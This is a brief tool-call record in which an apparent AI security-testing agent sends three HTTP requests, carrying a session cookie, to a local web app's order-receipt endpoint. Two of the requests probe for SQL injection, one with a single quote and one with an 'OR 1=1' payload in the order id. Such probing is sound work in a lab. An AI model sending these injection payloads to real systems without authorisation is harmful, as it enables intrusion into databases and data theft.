# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"receipt_non_numeric","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"max-body-size":900,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/order/abc/receipt"},"reason":"测试 order id 是否为 int 路由(非数字返回 404 还是 500)","tool_name":"do_http_request"},{"identifier":"receipt_quote","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"max-body-size":900,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/order/300123'/receipt"},"reason":"单引号探测 SQL 注入","tool_name":"do_http_request"},{"identifier":"receipt_or_true","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"max-body-size":900,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/order/300123 OR 1=1/receipt"},"reason":"布尔注入探测","tool_name":"do_http_request"}],"identifier":"receipt_sqli_probe"}
```

